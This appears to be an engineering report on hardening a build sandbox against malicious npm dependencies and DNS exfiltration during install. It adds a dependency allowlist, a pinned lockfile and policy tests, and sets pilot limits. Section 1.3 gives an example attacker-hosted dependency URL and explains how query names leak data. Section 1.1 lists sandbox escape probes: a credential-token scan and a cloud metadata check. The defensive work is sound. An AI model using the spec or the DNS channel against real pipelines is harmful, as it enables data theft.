# ASSET — Phase 9C-5D: Install-Egress Hardening and Pilot Readiness

**Date:** 2026-12-21 · **Baseline:** `6e21b94` (9C-5C, local) on
`feature/phase-9c3-real-builder` · **Staging deployed:** `eac7eaf` ·
**Production:** `b868f2f` (untouched) · **Budget spent: $0**
**Constraints honored:** no PAT/credential inspection, no production changes,
no live dispatch, no push/merge/deploy.

## Verdict

- **DNS risk: CONTAINED, not eliminated.** The only process that can issue DNS
  queries during installation is npm itself (`--ignore-scripts` ⇒ no dependency
  code runs), and npm's behavior is now driven exclusively by a server-validated
  lockfile whose every URL is pinned to `registry.npmjs.org`. Arbitrary-domain
  queries therefore have no remaining driver short of an npm/resolver
  implementation flaw. The firewall still permits port 53 generally during
  install (live-proven necessity, §3.3) — it is no longer reachable by anything
  attacker-controlled.
- **Conditional staging pilot: may continue** under the boundaries in §6.
  **Broader (multi-user) pilot access: NOT justified** until a filtering-resolver
  or hosts-pinned DNS-denied install passes a live validation gate (§4, §7).

---

## 1. Phase 1 evidence review (VERIFIED)

### 1.1 Live evidence (from 9C-5C, §8 of that doc)
- Final validation at master `eac7eaf`: generation job `sj_434f2557f70f47f381d0`
  (run `50879045761`, success) and revision job `sj_3d2f26b239d5475c972c`
  (run `50879305709`, success); versions persisted, v1 preserved.
- Run `50869249561` artifact `result.json` (read back via GitHub API in 9C-5C):
  `ok:true`, smoke `index_html/js_asset:true`, and **all four adversarial checks
  `true`** — `sudo_denied`, `runtime_token_unavailable`, `metadata_blocked`,
  `egress_blocked`. Server-side, success without all-true checks is rejected
  (`github_executor.py` `_validate_and_build_outcome`, required_checks tuple).
- Adversarial probes actually executed (`.github/workflows/builder-build.yml`
  build step, as `builder`): `sudo -n true` denial; `ACTIONS_RUNTIME_TOKEN`
  absent from all `/proc/*/environ` (with `env -i`); metadata IP
  `169.254.169.254` unreachable; `example.com` unreachable. Install-phase probes
  (before any package code): registry must return 200, `example.com` must fail.

### 1.2 Malicious-dependency-install test coverage (before this phase): GAP
- Coverage was string-posture only: workflow text asserts
  `npm install --ignore-scripts` (old `test_workflow_file_security_posture`) and
  SandboxExecutor fake asserts an `npm ci --ignore-scripts` exec string.
- **No test exercised a malicious dependency spec, off-registry lockfile URL,
  missing integrity, or script tampering.** The 9C-5C live template was benign,
  so this path was never adversarially tested. Closed in §5 (unit level);
  a live malicious-install dispatch remains outstanding (§7) because this phase
  forbids live dispatch.

### 1.3 DNS behavior during `npm install` (pre-9C-5D): REAL EXFIL CHANNEL
- `package.json` was agent-writable (`service.py` writable surface) and the
  GitHub executor uploaded request files verbatim — its `install_dependencies`
  is a no-op and `request.dependencies` (fixed template deps) was ignored on
  this path. A generated `package.json` could therefore contain e.g.
  `"react": "https://<attacker>.example/x.tgz"` or a `git+https://` dep.
- TCP egress was still limited to pre-resolved `registry.npmjs.org` IPs:443, so
  the **connection** would fail — but DNS port 53 was allowed to **any**
  destination (workflow install step). npm would emit resolver queries whose
  labels are attacker-chosen (hostnames in specs/metadata); a recursive resolver
  forwards them to the attacker's authoritative server. **Arbitrary data could
  thus leave the runner during install, encoded in query names, even though
  ordinary TCP was blocked.** This confirms the brief's warning: iptables TCP
  rules do not by themselves close the DNS channel.
- Who could issue queries? Only the npm process: `--ignore-scripts` suppresses
  preinstall/install/postinstall lifecycle scripts, so dependency tarball code
  does not execute during install. Remaining install-phase execution surface:
  the npm binary itself (tarball extraction, no exec) — i.e. an npm CVE class
  residual, not attacker code.

### 1.4 Code execution despite `--ignore-scripts`
- **Install phase:** no dependency code executes (lifecycle scripts suppressed;
  tarballs are extracted, not run). Verified behavior of npm ci/install;
  locally re-verified this phase (§5).
- **Build phase:** dependency code *does* execute when vite/tsc load
  config/plugins/imports — unavoidable for a JS build, and by design the
  generated app is untrusted code running as `builder`. Egress there is
  deny-all on both families **including DNS** (build step flushes and re-adds
  only loopback + established), so build-phase code cannot exfiltrate over the
  network; it can only poison the produced `dist/` (integrity of output is
  bounded by pinned+integrity-checked inputs, §2) or waste the 20m runner.

### 1.5 Shared-infrastructure residual (cannot be eliminated at $0)
GitHub-hosted runners are single-use VMs but share the host/kernel ecosystem
with other tenants. `builder` is a separate uid on a **shared kernel**: kernel
exploits, runner-agent vulnerabilities, and hypervisor issues are outside our
control. Treat the runner as a strong *containment* boundary (ephemeral,
credential-free, network-restricted, uid-separated), **not** a proven
multi-tenant security boundary — the same posture statement as 9C-5B R1,
reaffirmed here because it bounds how far pilot access may widen.

## 2. What was implemented (Phase 3)

Server-side dependency policy + pinned lockfile + `npm ci`. All free, all
enforced **before dispatch** in the trusted API process:

| File | Change |
|---|---|
| `apps/api/app/services/builder/template_package_lock.json` (new) | Pinned lockfile for the exact template deps: lockfileVersion 3, 73 packages, **every** `resolved` = `https://registry.npmjs.org/...`, every entry has `integrity`. Generated from the 9C-5C-verified template tree. |
| `service.py:40-48` | `TEMPLATE_DEV_DEPENDENCIES` extracted as a constant (single source of truth). |
| `service.py:61-86` | `_load_template_lockfile()` + `ensure_template_lockfile()`: injects the pinned lock when `package.json` is exactly the template shape but no lock was supplied (LLM-agent create flow; also lets pre-9C-5D stored versions rebuild). Deviating shapes are left for rejection. |
| `service.py:89-...` | `validate_dependency_policy(files)`: fails closed (`invalid_files`) unless — `package.json` keys ⊆ template keys (rejects `overrides`, `workspaces`, …); `scripts` exactly `{"build": "tsc -b && vite build"}` (rejects `preinstall` etc.); every dependency name allowlisted (template deps+devDeps only) with a **registry-semver-only** spec regex (rejects URLs, `git+`, `file:`, `link:`, `npm:`, `latest`, `*`); lockfile present, v3, root deps ≡ package.json, every `resolved` https + host exactly `registry.npmjs.org`, every non-root entry carries `integrity`. |
| `service.py:415-416` | Enforced in `execute_app_job` after writable-surface check (all service paths incl. stub). |
| `agent.py:164-187` (`_run_build_tool`) | Enforced before intermediate agent builds for real executors (mock exempt: it never runs npm/network; synthetic test file sets unaffected). Injection applied so agent-created sessions carry the lock into the persisted version. |
| `github_executor.py:216` (`create_workspace`) | Choke point: refuses to bundle/dispatch any non-conforming file set regardless of caller path. Zero GitHub API calls on rejection (tested). |
| `.github/workflows/builder-build.yml` (install step) | `npm install` → **`npm ci** --ignore-scripts …` (exact-tree, lockfile-driven fetches only); DNS comment rewritten to state the 9C-5D containment model. |
| `tests/test_studio_builder_github.py` | 6 new policy tests + executor choke-point test; posture test now requires `npm ci` and forbids `npm install`; `_request` fixture uses the real template set. |

Behavior preservation: template dependency set, build command, executor
protocol, job/version semantics unchanged. The SandboxExecutor already used
`npm ci` (now satisfiable — it previously required a lockfile the template
didn't ship; still disabled by its double gate).

## 3. Phase 2 assessment — options considered

### 3.1 Restrict DNS to a controlled resolver — INSUFFICIENT alone
Pointing `resolv.conf` at one resolver IP and allowing only it:53 stops queries
to *arbitrary resolver IPs*, but a recursive resolver happily forwards
attacker-chosen names to the attacker's authoritative NS. The exfiltration
channel (queried names) survives intact. Rejected as a standalone fix; useful
only as defense-in-depth under a filtering design.

### 3.2 Local filtering resolver / hosts-pinning + DNS-deny — STRONGEST network-level, DEFERRED
A trusted local proxy that answers only `registry.npmjs.org` (or /etc/hosts
pinning + drop port 53 during install, uid-owner-scoped proxy egress) would
close even the npm-process DNS surface. Deferred because: (a) this phase
forbids live dispatch, so it cannot be runtime-verified — the 9C-5C history
shows resolver behavior on GitHub runners is exactly where blind changes broke
repeatedly; (b) embedded-proxy complexity in a no-checkout workflow. This is
the named next hardening milestone (§7), gated on a live-validation approval.

### 3.3 Prefetch/offline verified cache — DEFERRED
Trusted prefetch + `npm ci --offline` removes install-phase DNS entirely but
needs a trusted fetch step (still DNS-driven by the same specs — only safe
*combined* with §2's validation) plus cache storage/poisoning analysis
(`actions/cache` would add an unpinned-action-class surface). The implemented
lockfile pinning captures most of the value without new infrastructure.

### 3.4 Implemented: spec allowlist + lockfile pinning + integrity (server-side)
Free, unit-testable now, no live-behavior change to the proven network path:
npm ci's network activity is fully determined by the validated lock — fixed
hostname, fixed tarball URLs, integrity-checked. This removes the *driver* for
arbitrary DNS queries rather than trying to filter them after the fact.

## 4. Is the DNS risk resolved?

**Contained to a named residual; not formally eliminated.**
- Eliminated: attacker-driven DNS queries (specs/metadata can no longer name
  attacker hosts; no dependency code executes during install to issue queries;
  build phase denies DNS outright).
- Remaining: (i) npm process needs DNS for the fixed `registry.npmjs.org`
  name — queries carry no attacker-controlled labels; (ii) an npm/resolver
  implementation vulnerability using that same channel; (iii) shared-kernel
  runner residuals (§1.5). Eliminating (i)/(ii) requires §3.2 under a live gate.

## 5. Tests and results (VERIFIED this phase)

- New: `test_dependency_policy_template_passes`,
  `test_dependency_policy_rejects_url_git_and_file_specs` (https tarball,
  `git+https`, `file:`, `link:`, `npm:`, `latest`, `*`),
  `test_dependency_policy_rejects_non_allowlisted_package`,
  `test_dependency_policy_rejects_overrides_and_script_tampering`,
  `test_dependency_policy_rejects_off_registry_or_unpinned_lockfile`
  (evil resolved host, http scheme, missing integrity, root mismatch, missing
  lockfile), `test_github_executor_choke_point_rejects_before_dispatch`
  (zero API calls), strengthened workflow posture (`npm ci` required).
- Suites: `test_studio_builder_github.py` + `test_studio_builder_real.py` +
  `test_studio_builder_foundation.py` + `test_llm_json_retry.py` — **exit 0**.
- Ruff: clean on `app/services/builder` + github tests.
- Real local build: template generated from current code → policy PASS →
  `npm ci --ignore-scripts --no-audit --no-fund` → `npm run build` **succeeded**
  (dist produced; 16 modules). This is the exact install command now used live.
- NOT done (by instruction): any live GitHub dispatch of the new code. First
  live `npm ci` run is a 9C-5E gate item (§7); until then staging continues to
  run the proven `eac7eaf` build, and the new code is not deployed.

## 6. Pilot operating boundaries (effective immediately, staging only)

| Dimension | Boundary |
|---|---|
| Permitted users | Owner-operated staging accounts only (disposable validation accounts as in 9C-5C). No public/self-serve access. |
| Production | Executor env unset on production; production SHA `b868f2f` untouched; no prod enablement path in this phase. |
| Concurrency | Per-job workflow `concurrency` group (one run per job; duplicates queue). Treat **1 concurrent builder run** as the operating norm (shared free pool); do not batch. |
| Timeouts | Server executor poll timeout 900s; workflow `timeout-minutes: 20`; bundle TTL 300s one-time. Agent caps: 8 steps / 3 builds / 60k tokens per job. |
| Source limits | ≤60 files, ≤256KB/file, ≤2MB total (validated server-side); allowed extensions only. |
| Artifact limits | ≤25MB compressed, ≤100MB total uncompressed, ≤25MB/file, ≤500 entries, no duplicates/symlinks/special files (`github_executor` constants). |
| Cancellation/cleanup | Queued-job cancellation only (running-job cancellation still unimplemented — known limitation). Runner is ephemeral/single-use; `terminate()` cancels unfinished runs; artifacts retained 1 day; bundles one-time/300s. |
| Dependency policy | Template allowlist only (§2); pinned lockfile; `npm ci --ignore-scripts`; any deviation = job rejected pre-dispatch. No new packages without a template-change phase. |
| Monitoring | GitHub run conclusions + staging structured logs for `builder_unavailable`/`build_failed` spikes; adversarial booleans bound into every accepted result; watch free-pool consumption (unknown exact balance — a hard stop, never a bill, is the $0 guarantee). |
| Immediate disable if | Any adversarial check false/missing on an accepted build; any off-registry fetch observed; any credential-bearing string in artifacts/logs; unexplained egress-probe pass; GitHub bills/pool anomalies; runner-image changes breaking probe assumptions. **Disable = unset `STUDIO_BUILDER_GITHUB_ENABLED` (or executor→mock) on staging; rollback target staging `eac7eaf`.** |

## 7. Recommendation / next milestone

**9C-5E (gated): deploy-and-prove.** Owner-approved sequence: (1) push+PR this
branch tip → CI → merge; (2) deliberate staging deploy at the new master SHA;
(3) one controlled live dispatch (disposable project) proving `npm ci` +
policy + all-true probes end-to-end, plus one **adversarial** live dispatch
(malicious package.json spec) proving pre-dispatch rejection; (4) only then
evaluate §3.2 filtering-resolver/hosts-pinning as a follow-up hardening phase.

**Broader pilot access: not justified yet** — pending 9C-5E live proof of the
new install path and acceptance of the §1.5 shared-runner residual.

---

**Evidence:** test runs §5 (exit 0, ruff clean, local ci+build success);
9C-5C live runs/artifacts §1.1; code references §2. Nothing pushed, merged,
deployed, or dispatched; production untouched; $0 spent.
